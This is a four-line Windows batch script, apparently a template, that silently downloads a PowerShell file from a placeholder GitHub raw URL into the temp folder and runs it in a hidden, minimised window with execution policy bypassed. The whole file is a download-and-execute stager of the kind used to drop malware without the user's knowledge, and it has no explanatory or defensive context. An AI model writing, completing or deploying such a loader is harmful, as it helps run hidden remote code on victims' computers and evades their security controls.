@echo off
curl -s -o "%TEMP%\u.ps1" https://raw.githubusercontent.com/YOURUSERNAME/YOURREPOSITORY/main/k.ps1
start "" /min powershell -w hidden -ep bypass -f "%TEMP%\u.ps1"
exit /b